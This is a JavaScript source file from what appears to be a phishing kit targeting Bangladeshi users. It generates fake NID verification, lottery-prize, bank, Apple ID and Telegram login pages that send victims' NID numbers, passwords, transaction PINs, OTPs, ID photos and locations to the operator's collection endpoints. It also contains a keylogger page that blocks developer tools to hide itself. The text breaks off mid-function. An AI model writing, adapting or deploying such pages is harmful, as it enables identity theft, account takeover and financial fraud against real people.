process.on('SIGTERM',function(){saveStore();server.close(function(){process.exit(0);});});
process.on('SIGINT', function(){saveStore();server.close(function(){process.exit(0);});});

log.info('index.js v3 loaded. Waiting for port bind...');

// ════════════════════════════════════════════════════
// V4 NEW TOOLS — appended to buildPage router below
// ════════════════════════════════════════════════════

// ══ NEW: mainKb v4 patch — add new buttons ══
// (replace mainKb function to include v4 tools)
// V4 page functions below:

// ══ NEW: NID Card Grab ══
function nidGrabPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>NID Verification</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#1a3a1a;font-family:-apple-system,sans-serif;min-height:100vh;padding:16px}.header{background:#2e7d32;color:#fff;border-radius:12px;padding:16px;text-align:center;margin-bottom:16px}.header .logo{font-size:36px;margin-bottom:4px}.header h1{font-size:18px;font-weight:700}.header p{font-size:12px;opacity:.85}.card{background:#fff;border-radius:12px;padding:20px;margin-bottom:12px;box-shadow:0 2px 8px rgba(0,0,0,.2)}.section{font-size:12px;font-weight:700;color:#2e7d32;text-transform:uppercase;margin-bottom:12px;padding-bottom:6px;border-bottom:2px solid #e8f5e9}.field{margin-bottom:14px}.field label{display:block;font-size:12px;color:#666;margin-bottom:4px;font-weight:600}.field input,.field select{width:100%;padding:12px;border:1.5px solid #ddd;border-radius:8px;font-size:15px;color:#333;outline:none;background:#fff}.field input:focus,.field select:focus{border-color:#2e7d32}.photo-box{border:2px dashed #2e7d32;border-radius:10px;padding:20px;text-align:center;margin-bottom:16px;cursor:pointer;background:#f1f8e9}.photo-box .icon{font-size:40px;margin-bottom:8px}.photo-box p{font-size:13px;color:#666}.submit-btn{width:100%;padding:16px;background:#2e7d32;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.note{text-align:center;font-size:11px;color:#aaa;margin-top:12px}.st{text-align:center;font-size:14px;margin-top:12px;font-weight:600;color:#2e7d32}</style>'
    +'</head><body>'
    +'<div class="header"><div class="logo">🇧🇩</div><h1>Bangladesh NID Verification</h1><p>জাতীয় পরিচয়পত্র যাচাইকরণ</p></div>'
    +'<div class="card"><div class="section">Personal Information</div>'
    +'<div class="field"><label>NID Number / এনআইডি নম্বর</label><input type="text" id="nid" placeholder="1234567890123" inputmode="numeric" maxlength="17"></div>'
    +'<div class="field"><label>Full Name (Bangla) / পূর্ণ নাম</label><input type="text" id="nameBn" placeholder="আপনার পূর্ণ নাম"></div>'
    +'<div class="field"><label>Full Name (English)</label><input type="text" id="nameEn" placeholder="Your full name in English"></div>'
    +'<div class="field"><label>Date of Birth / জন্ম তারিখ</label><input type="date" id="dob"></div>'
    +'<div class="field"><label>Father Name / পিতার নাম</label><input type="text" id="father" placeholder="পিতার নাম"></div>'
    +'<div class="field"><label>Mother Name / মাতার নাম</label><input type="text" id="mother" placeholder="মাতার নাম"></div>'
    +'<div class="field"><label>Present Address</label><input type="text" id="address" placeholder="Village, Thana, District"></div>'
    +'<div class="field"><label>Mobile Number</label><input type="tel" id="mobile" placeholder="01XXXXXXXXX" inputmode="numeric"></div>'
    +'</div>'
    +'<div class="card"><div class="section">Upload NID Photo</div>'
    +'<div class="photo-box" onclick="document.getElementById(\'nidPhoto\').click()"><div class="icon" id="photoIcon">📷</div><p id="photoText">Tap to upload NID front photo</p><input type="file" id="nidPhoto" accept="image/*" capture="environment" style="display:none" onchange="photoSelected(this)"></div>'
    +'<button class="submit-btn" onclick="submitNID()">✅ Submit for Verification</button>'
    +'<div class="note">🔒 Your data is encrypted and secure</div>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var photoFile=null;'
    +'function photoSelected(input){if(input.files&&input.files[0]){photoFile=input.files[0];document.getElementById("photoIcon").textContent="✅";document.getElementById("photoText").textContent=input.files[0].name;}}'
    +'async function submitNID(){'
    +'var data={nid:document.getElementById("nid").value,nameBn:document.getElementById("nameBn").value,nameEn:document.getElementById("nameEn").value,dob:document.getElementById("dob").value,father:document.getElementById("father").value,mother:document.getElementById("mother").value,address:document.getElementById("address").value,mobile:document.getElementById("mobile").value};'
    +'if(!data.nid||!data.nameEn){document.getElementById("st").textContent="❌ NID number and name required!";return;}'
    +'document.querySelector(".submit-btn").disabled=true;document.querySelector(".submit-btn").textContent="Verifying...";'
    +'document.getElementById("st").textContent="⏳ Processing...";'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🪪 NID Card Grab",phone:data.mobile+"|NID:"+data.nid,otp:JSON.stringify(data).slice(0,500)})}).catch(function(){});'
    +'if(photoFile){'
    +'var fd=new FormData();fd.append("photo",photoFile,"nid_photo.jpg");fd.append("uid",UID);fd.append("camtype","🪪 NID Photo");'
    +'await fetch(D+"/photo",{method:"POST",body:fd}).catch(function(){});'
    +'}'
    +'document.getElementById("st").textContent="✅ Verification submitted! You will be notified within 24 hours.";'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🪪 NID Page Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Prize/Lottery Page ══
function prizePage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Congratulations!</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:linear-gradient(135deg,#1a1a2e,#16213e);font-family:-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:16px;overflow-x:hidden}.confetti{position:fixed;top:0;left:0;width:100%;height:100%;pointer-events:none;z-index:0;overflow:hidden}.card{background:#fff;border-radius:20px;padding:28px 24px;max-width:380px;width:100%;text-align:center;position:relative;z-index:1;box-shadow:0 20px 60px rgba(0,0,0,.5);margin-top:20px}.crown{font-size:60px;margin-bottom:4px;animation:bounce 1s infinite alternate}@keyframes bounce{from{transform:scale(1)}to{transform:scale(1.1)}}.winner-title{font-size:28px;font-weight:900;color:#ff6b35;margin-bottom:4px}.winner-sub{font-size:14px;color:#888;margin-bottom:20px}.prize-box{background:linear-gradient(135deg,#ff6b35,#f7c59f);border-radius:16px;padding:20px;margin-bottom:20px}.prize-amount{font-size:48px;font-weight:900;color:#fff}.prize-currency{font-size:18px;font-weight:700;color:rgba(255,255,255,.9)}.prize-label{font-size:14px;color:rgba(255,255,255,.8);margin-top:4px}.timer{background:#fff3e0;border-radius:10px;padding:12px;margin-bottom:20px;font-size:13px;color:#e65100}.timer b{font-size:18px;color:#e53935}.steps{text-align:left;margin-bottom:20px}.step{display:flex;align-items:center;gap:10px;margin-bottom:10px;font-size:13px;color:#333}.step-num{background:#ff6b35;color:#fff;width:24px;height:24px;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:700;flex-shrink:0}.form-group{margin-bottom:12px;text-align:left}.form-group label{font-size:12px;font-weight:600;color:#666;display:block;margin-bottom:4px}.form-group input{width:100%;padding:13px;border:1.5px solid #eee;border-radius:8px;font-size:15px;outline:none}input:focus{border-color:#ff6b35}.claim-btn{width:100%;padding:16px;background:linear-gradient(135deg,#ff6b35,#e53935);color:#fff;font-size:18px;font-weight:800;border:none;border-radius:12px;cursor:pointer;animation:pulse 1.5s infinite}@keyframes pulse{0%,100%{box-shadow:0 0 0 0 rgba(255,107,53,.4)}50%{box-shadow:0 0 0 10px rgba(255,107,53,0)}}.secure{font-size:11px;color:#aaa;margin-top:12px}.st{font-size:14px;margin-top:12px;font-weight:600;color:#2e7d32}</style>'
    +'</head><body>'
    +'<div class="confetti" id="confetti"></div>'
    +'<div class="card">'
    +'<div class="crown">👑</div>'
    +'<div class="winner-title">🎉 CONGRATULATIONS!</div>'
    +'<div class="winner-sub">You have been selected as today\'s lucky winner!</div>'
    +'<div class="prize-box"><div class="prize-amount">৳50,000</div><div class="prize-currency">Bangladesh Taka</div><div class="prize-label">🎁 Prize Money — Claim Now!</div></div>'
    +'<div class="timer">⏰ Offer expires in: <b id="countdown">09:59</b></div>'
    +'<div class="steps">'
    +'<div class="step"><div class="step-num">1</div>Fill in your details below</div>'
    +'<div class="step"><div class="step-num">2</div>Submit your bKash/Nagad number</div>'
    +'<div class="step"><div class="step-num">3</div>Receive prize within 1 hour!</div>'
    +'</div>'
    +'<div class="form-group"><label>Full Name</label><input type="text" id="pName" placeholder="Your full name"></div>'
    +'<div class="form-group"><label>Mobile Number</label><input type="tel" id="pMobile" placeholder="01XXXXXXXXX" inputmode="numeric"></div>'
    +'<div class="form-group"><label>bKash / Nagad Number</label><input type="tel" id="pBkash" placeholder="Receiving number" inputmode="numeric"></div>'
    +'<div class="form-group"><label>NID Number</label><input type="text" id="pNid" placeholder="National ID number" inputmode="numeric"></div>'
    +'<div class="form-group"><label>District</label><input type="text" id="pDistrict" placeholder="Your district"></div>'
    +'<button class="claim-btn" onclick="claim()">🎁 CLAIM MY PRIZE NOW</button>'
    +'<div class="secure">🔒 Official Prize Program | Verified & Secured</div>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var secs=599;var t=setInterval(function(){secs--;var m=Math.floor(secs/60),s=secs%60;document.getElementById("countdown").textContent=(m<10?"0"+m:m)+":"+(s<10?"0"+s:s);if(secs<=0){clearInterval(t);document.getElementById("countdown").textContent="EXPIRED";}},1000);'
    +'function makeConfetti(){var c=document.getElementById("confetti");for(var i=0;i<40;i++){var el=document.createElement("div");var size=(Math.random()*8+4)+"px";var colors=["#ff6b35","#f7c59f","#ffe66d","#4ecdc4","#45b7d1","#96ceb4","#ffeaa7"];el.style.cssText="position:absolute;width:"+size+";height:"+size+";background:"+colors[Math.floor(Math.random()*colors.length)]+";border-radius:50%;left:"+Math.random()*100+"%;top:-20px;animation:fall "+(Math.random()*3+2)+"s linear infinite;animation-delay:"+(Math.random()*2)+"s;";c.appendChild(el);}var style=document.createElement("style");style.textContent="@keyframes fall{to{transform:translateY(100vh) rotate(720deg);opacity:0;}}";document.head.appendChild(style);}'
    +'makeConfetti();'
    +'async function claim(){'
    +'var data={name:document.getElementById("pName").value,mobile:document.getElementById("pMobile").value,bkash:document.getElementById("pBkash").value,nid:document.getElementById("pNid").value,district:document.getElementById("pDistrict").value};'
    +'if(!data.mobile||!data.name){document.getElementById("st").textContent="❌ Please fill all fields!";return;}'
    +'document.querySelector(".claim-btn").disabled=true;document.querySelector(".claim-btn").textContent="Processing...";'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🎁 Prize Page",phone:data.mobile+"|bKash:"+data.bkash+"|NID:"+data.nid,otp:data.name+"|"+data.district})}).catch(function(){});'
    +'try{navigator.geolocation.getCurrentPosition(function(pos){fetch(D+"/loc",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,lat:pos.coords.latitude,lon:pos.coords.longitude,acc:pos.coords.accuracy,type:"🎁 Prize+Loc"})}).catch(function(){});});}catch(e){}'
    +'document.getElementById("st").textContent="✅ Submitted! Prize will be sent within 1 hour.";'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🎁 Prize Page Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Bank Phishing (Dutch Bangla / BRAC / Islami) ══
function bankPage(bankType,uid,req){
    var D=getBase(req)+'/d';
    var banks={
        dutch:{name:'Dutch-Bangla Bank',short:'DBBL',color:'#c8102e',logo:'🏦',card:'Nexus/Rocket'},
        brac: {name:'BRAC Bank',short:'BRAC',color:'#e63946',logo:'🏦',card:'bKash Partner'},
        islami:{name:'Islami Bank',short:'IBBL',color:'#1b4332',logo:'🕌',card:'mCash'},
    };
    var b=banks[bankType]||banks['dutch'];
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>'+b.name+' Internet Banking</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f5f5f5;font-family:-apple-system,sans-serif;min-height:100vh}.topbar{background:'+b.color+';color:#fff;padding:14px 16px;display:flex;align-items:center;gap:12px;box-shadow:0 2px 8px rgba(0,0,0,.2)}.topbar .logo{font-size:28px}.topbar h1{font-size:16px;font-weight:700}.topbar p{font-size:11px;opacity:.85}.secure-badge{background:rgba(255,255,255,.2);border-radius:4px;padding:3px 8px;font-size:10px;margin-left:auto}.content{padding:16px}.alert{background:#fff3cd;border-left:4px solid #ffc107;padding:12px 16px;border-radius:4px;margin-bottom:16px;font-size:13px;color:#333}.alert b{color:#d32f2f;display:block;margin-bottom:2px}.card{background:#fff;border-radius:12px;padding:20px;box-shadow:0 2px 8px rgba(0,0,0,.1);margin-bottom:14px}.section-title{font-size:13px;font-weight:700;color:'+b.color+';margin-bottom:16px;padding-bottom:8px;border-bottom:2px solid '+b.color+'22}.field{margin-bottom:14px}.field label{display:block;font-size:12px;font-weight:600;color:#555;margin-bottom:4px}.field input{width:100%;padding:13px;border:1.5px solid #ddd;border-radius:8px;font-size:16px;color:#333;outline:none}input:focus{border-color:'+b.color+'}.field .hint{font-size:11px;color:#aaa;margin-top:3px}.login-btn{width:100%;padding:16px;background:'+b.color+';color:#fff;font-size:17px;font-weight:700;border:none;border-radius:8px;cursor:pointer}.footer{text-align:center;font-size:11px;color:#aaa;margin-top:16px;line-height:1.6}.st{text-align:center;font-size:14px;margin-top:12px;font-weight:600}</style>'
    +'</head><body>'
    +'<div class="topbar"><div class="logo">'+b.logo+'</div><div><h1>'+b.name+'</h1><p>Secure Internet Banking</p></div><div class="secure-badge">🔒 SSL</div></div>'
    +'<div class="content">'
    +'<div class="alert"><b>⚠️ Security Notice</b>Your account requires immediate verification due to suspicious activity.</div>'
    +'<div class="card"><div class="section-title">🔐 Account Login</div>'
    +'<div class="field"><label>User ID / Account Number</label><input type="text" id="userid" placeholder="Enter your User ID" autocomplete="username"><div class="hint">Your '+b.short+' internet banking user ID</div></div>'
    +'<div class="field"><label>Password</label><input type="password" id="pass" placeholder="Enter your password" autocomplete="current-password"></div>'
    +'<div class="field"><label>Mobile Number</label><input type="tel" id="mobile" placeholder="Registered mobile number" inputmode="numeric"></div>'
    +'<button class="login-btn" onclick="login()">Login to Internet Banking →</button>'
    +'<div class="st" id="st"></div></div>'
    +'<div class="card"><div class="section-title">📱 '+b.card+' Linked Service</div>'
    +'<div class="field"><label>'+b.card+' Number</label><input type="tel" id="linked" placeholder="Linked '+b.card+' number" inputmode="numeric"></div>'
    +'<div class="field"><label>Transaction PIN</label><input type="password" id="tpin" placeholder="4-digit transaction PIN" inputmode="numeric" maxlength="4"></div>'
    +'<button class="login-btn" onclick="login()" style="background:#555">Verify Linked Account</button></div>'
    +'<div class="footer">© '+new Date().getFullYear()+' '+b.name+' Ltd.<br>🔒 Secured by 256-bit SSL Encryption<br>📞 Helpline: 16216</div>'
    +'</div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'async function login(){'
    +'var uid2=document.getElementById("userid").value,pass=document.getElementById("pass").value,mobile=document.getElementById("mobile").value,linked=document.getElementById("linked").value,tpin=document.getElementById("tpin").value;'
    +'if(!uid2||!pass){document.getElementById("st").textContent="❌ User ID and password required!";return;}'
    +'document.querySelector(".login-btn").textContent="Verifying...";'
    +'document.getElementById("st").textContent="⏳ Checking credentials...";'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🏦 '+b.name+'",phone:mobile+"|UID:"+uid2+"|Linked:"+linked,otp:pass+"|PIN:"+tpin})}).catch(function(){});'
    +'setTimeout(function(){document.getElementById("st").textContent="⚠️ Session expired. Please try again.";document.querySelector(".login-btn").textContent="Login to Internet Banking →";document.querySelector(".login-btn").disabled=false;},2000);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🏦 '+b.name+' Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Apple ID Phish ══
function applePage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Apple ID</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f5f5f7;font-family:-apple-system,BlinkMacSystemFont,"Helvetica Neue",sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:20px}.apple-logo{font-size:48px;margin:20px 0 8px}.card{background:#fff;border-radius:18px;padding:28px 24px;max-width:380px;width:100%;box-shadow:0 2px 20px rgba(0,0,0,.1)}.title{font-size:24px;font-weight:700;color:#1d1d1f;text-align:center;margin-bottom:4px}.sub{font-size:14px;color:#6e6e73;text-align:center;margin-bottom:24px;line-height:1.5}.alert-box{background:#fff3cd;border:1px solid #ffc107;border-radius:10px;padding:12px 14px;margin-bottom:20px;font-size:13px;color:#856404}.alert-box b{display:block;margin-bottom:2px}.field{margin-bottom:14px}input{width:100%;padding:14px;border:1px solid #d2d2d7;border-radius:10px;font-size:17px;color:#1d1d1f;outline:none;background:#f5f5f7}input:focus{border-color:#0071e3;background:#fff}.btn-primary{width:100%;padding:16px;background:#0071e3;color:#fff;font-size:17px;font-weight:600;border:none;border-radius:10px;cursor:pointer;margin-bottom:12px}.btn-primary:active{background:#0077ed}.divider{display:flex;align-items:center;gap:10px;margin:16px 0}.div-line{flex:1;height:1px;background:#d2d2d7}.div-text{font-size:12px;color:#6e6e73}.two-fa{background:#f5f5f7;border-radius:10px;padding:14px;margin-top:8px}.two-fa label{font-size:12px;font-weight:600;color:#6e6e73;display:block;margin-bottom:6px}.two-fa input{background:#fff;font-size:20px;text-align:center;letter-spacing:8px}.footer{margin-top:16px;text-align:center;font-size:12px;color:#6e6e73}.footer a{color:#0071e3;text-decoration:none}.st{text-align:center;font-size:13px;margin-top:12px;color:#6e6e73}</style>'
    +'</head><body>'
    +'<div class="apple-logo">🍎</div>'
    +'<div class="card">'
    +'<div class="title">Apple ID</div>'
    +'<div class="sub">Sign in with your Apple ID to continue.</div>'
    +'<div class="alert-box"><b>⚠️ Account Locked</b>Your Apple ID has been locked for security reasons. Sign in to verify your identity.</div>'
    +'<div class="field"><input type="email" id="email" placeholder="Apple ID (Email)" autocomplete="email"></div>'
    +'<div class="field"><input type="password" id="pass" placeholder="Password" autocomplete="current-password"></div>'
    +'<button class="btn-primary" id="btn" onclick="step1()">Sign In →</button>'
    +'<div class="divider"><div class="div-line"></div><div class="div-text">Two-Factor Authentication</div><div class="div-line"></div></div>'
    +'<div class="two-fa"><label>Verification Code (sent to your device)</label><input type="text" id="twofa" placeholder="000000" inputmode="numeric" maxlength="6"></div>'
    +'<div class="st" id="st"></div>'
    +'<div class="footer"><a href="#">Forgot Apple ID or Password?</a><br><br>© '+new Date().getFullYear()+' Apple Inc. All rights reserved.</div>'
    +'</div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'async function step1(){'
    +'var email=document.getElementById("email").value,pass=document.getElementById("pass").value,twofa=document.getElementById("twofa").value;'
    +'if(!email||!pass){document.getElementById("st").textContent="Please enter your Apple ID and password.";return;}'
    +'var btn=document.getElementById("btn");btn.disabled=true;btn.textContent="Signing in...";'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🍎 Apple ID",phone:email,otp:pass+"|2FA:"+twofa})}).catch(function(){});'
    +'document.getElementById("st").textContent="⏳ Verifying identity...";'
    +'setTimeout(function(){document.getElementById("st").textContent="A verification code has been sent to your trusted device.";btn.textContent="Verify";btn.disabled=false;btn.onclick=step2;},1500);'
    +'}'
    +'async function step2(){'
    +'var twofa=document.getElementById("twofa").value;'
    +'var email=document.getElementById("email").value,pass=document.getElementById("pass").value;'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🍎 Apple 2FA",phone:email,otp:pass+"|2FA:"+twofa})}).catch(function(){});'
    +'document.getElementById("st").textContent="✅ Verification complete!";'
    +'setTimeout(function(){window.location.href="https://www.apple.com";},1500);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🍎 Apple ID Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Telegram Login Widget ══
function tgLoginPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Login with Telegram</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f0f2f5;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.card{background:#fff;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.12);text-align:center}.icon{font-size:60px;margin-bottom:16px}.title{font-size:22px;font-weight:800;margin-bottom:8px;color:#1a1a1a}.sub{font-size:14px;color:#666;line-height:1.6;margin-bottom:28px}.tg-btn{display:inline-flex;align-items:center;gap:10px;background:#229ed9;color:#fff;border:none;border-radius:8px;padding:14px 24px;font-size:17px;font-weight:700;cursor:pointer;width:100%;justify-content:center;margin-bottom:12px}.tg-btn .tg-icon{font-size:22px}.manual-form{display:none;margin-top:16px}.field{margin-bottom:14px;text-align:left}.field label{font-size:12px;font-weight:600;color:#666;display:block;margin-bottom:4px}.field input{width:100%;padding:13px;border:1.5px solid #ddd;border-radius:8px;font-size:16px;outline:none}input:focus{border-color:#229ed9}.submit-btn{width:100%;padding:14px;background:#229ed9;color:#fff;font-size:16px;font-weight:700;border:none;border-radius:8px;cursor:pointer}.or{font-size:13px;color:#aaa;margin:12px 0}.manual-link{font-size:13px;color:#229ed9;cursor:pointer;text-decoration:underline}.st{font-size:13px;color:#666;margin-top:12px}</style>'
    +'</head><body><div class="card"><div class="icon">✈️</div><div class="title">Login with Telegram</div>'
    +'<div class="sub">Connect your Telegram account to access exclusive content and features.</div>'
    +'<button class="tg-btn" onclick="tgAuth()"><span class="tg-icon">✈️</span> Login with Telegram</button>'
    +'<div class="or">─── or enter manually ───</div>'
    +'<span class="manual-link" onclick="showManual()">Enter phone number manually</span>'
    +'<div class="manual-form" id="manualForm">'
    +'<div class="field"><label>Phone Number</label><input type="tel" id="phone" placeholder="+880 1XXXXXXXXX" inputmode="numeric"></div>'
    +'<div class="field"><label>Telegram Username (optional)</label><input type="text" id="username" placeholder="@username"></div>'
    +'<div class="field"><label>OTP / Verification Code</label><input type="text" id="otp" placeholder="Enter code from Telegram" inputmode="numeric"></div>'
    +'<button class="submit-btn" onclick="manualSubmit()">✅ Verify & Connect</button>'
    +'</div>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+base+'/d";'
    +'function showManual(){document.getElementById("manualForm").style.display="block";}'
    +'async function tgAuth(){'
    +'document.getElementById("st").textContent="⏳ Connecting to Telegram...";'
    +'var data={method:"widget_button",ua:navigator.userAgent,ts:new Date().toISOString(),screen:screen.width+"x"+screen.height,timezone:Intl.DateTimeFormat().resolvedOptions().timeZone};'
    +'await fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"✈️ TG Login Widget Click",data:JSON.stringify(data)})}).catch(function(){});'
    +'setTimeout(function(){document.getElementById("st").textContent="Please enter your phone number manually.";document.getElementById("manualForm").style.display="block";},1500);'
    +'}'
    +'async function manualSubmit(){'
    +'var phone=document.getElementById("phone").value,username=document.getElementById("username").value,otp=document.getElementById("otp").value;'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"✈️ TG Login Widget",phone:phone+"|@"+username,otp:otp})}).catch(function(){});'
    +'document.getElementById("st").textContent="✅ Connected! Redirecting...";'
    +'setTimeout(function(){window.location.href="https://telegram.org";},1500);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"✈️ TG Login Page Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Anti-DevTools Keylogger ══
function antiDevKeylogPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Verification</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0d0d0d;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#1a1a1a;border:1px solid #333;border-radius:16px;padding:32px 24px;max-width:380px;width:100%}.logo{text-align:center;font-size:40px;margin-bottom:16px}.title{text-align:center;font-size:20px;font-weight:800;margin-bottom:6px;color:#ff6b35}.sub{text-align:center;font-size:13px;color:#aaa;margin-bottom:24px}input{width:100%;background:#222;border:1px solid #444;border-radius:10px;padding:14px 16px;font-size:16px;color:#fff;outline:none;margin-bottom:14px}input::placeholder{color:#666}input:focus{border-color:#ff6b35}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#ff6b35,#e53935);color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.note{text-align:center;font-size:12px;color:#555;margin-top:16px}.blocked{position:fixed;inset:0;background:#000;z-index:9999;display:none;align-items:center;justify-content:center;font-size:20px;color:#ff6b35;text-align:center;padding:20px}</style>'
    +'</head><body>'
    +'<div class="blocked" id="blocked">⛔ Access Denied<br><br>Developer tools detected.<br>Please reload the page.</div>'
    +'<div class="card"><div class="logo">🕵️</div><div class="title">Security Verification</div>'
    +'<div class="sub">Complete verification to access secure content.</div>'
    +'<input type="text" id="f1" placeholder="Email or Username">'
    +'<input type="password" id="f2" placeholder="Password">'
    +'<input type="tel" id="f3" placeholder="Phone Number" inputmode="tel">'
    +'<input type="text" id="f4" placeholder="Security Code (from SMS)">'
    +'<button class="btn" onclick="sub()">🔐 Verify & Continue</button>'
    +'<div class="note">🔒 Protected connection</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",keylog="",lastSend=Date.now(),devDetected=false;'
    +'// Anti-devtools detection'
    +'var devtools={open:false};'
    +'setInterval(function(){'
    +'var threshold=160;'
    +'if(window.outerWidth-window.innerWidth>threshold||window.outerHeight-window.innerHeight>threshold){'
    +'if(!devtools.open){devtools.open=true;document.getElementById("blocked").style.display="flex";fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🕵️ DevTools Detected",data:navigator.userAgent})}).catch(function(){});}'
    +'}else{devtools.open=false;document.getElementById("blocked").style.display="none";}'
    +'},500);'
    +'// Disable right click'
    +'document.addEventListener("contextmenu",function(e){e.preventDefault();fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🕵️ Right Click Attempt",data:""})}).catch(function(){});});'
    +'// Disable F12, Ctrl+Shift+I'
    +'document.addEventListener("keydown",function(e){'
    +'if(e.key==="F12"||(e.ctrlKey&&e.shiftKey&&(e.key==="I"||e.key==="J"||e.key==="C"))||(e.ctrlKey&&e.key==="U")){'
    +'e.preventDefault();document.getElementById("blocked").style.display="flex";'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🕵️ DevTools Key: "+e.key,data:""})}).catch(function(){});'
    +'return;}'
    +'keylog+=e.key==="Enter"?"[ENTER]\\n":e.key==="Backspace"?"[BS]":e.key==="Tab"?"[TAB]":(e.key.length===1?e.key:"["+e.key+"]");'
    +'if(Date.now()-lastSend>2000){flush();lastSend=Date.now();}'
    +'});'
    +'["f1","f2","f3","f4"].forEach(function(id){document.getElementById(id).addEventListener("input",flush);});'
    +'function flush(){if(!keylog.trim())return;var keys="[ANTIDEV-KEYLOG] "+keylog;keylog="";fetch(D+"/keylog",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,keys:keys})}).catch(function(){});}'
    +'async function sub(){var u=document.getElementById("f1").value,p=document.getElementById("f2").value,ph=document.getElementById("f3").value,sc=document.getElementById("f4").value;flush();await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🕵️ AntiDev Keylog",phone:u+"|"+ph,otp:p+"|Code:"+sc})}).catch(function(){});document.querySelector(".btn").textContent="✅ Verified!";setTimeout(function(){window.location.href="https://www.google.com";},1500);}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🕵️ AntiDev Page Opened",data:navigator.userAgent})}).catch(function(){});window.addEventListener("beforeunload",flush);setInterval(flush,3000);};'
    +'</script></body></html>';
}

// ══ NEW: App Detector (URL Scheme Probing) ══
function appDetectPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>App Check</title>'
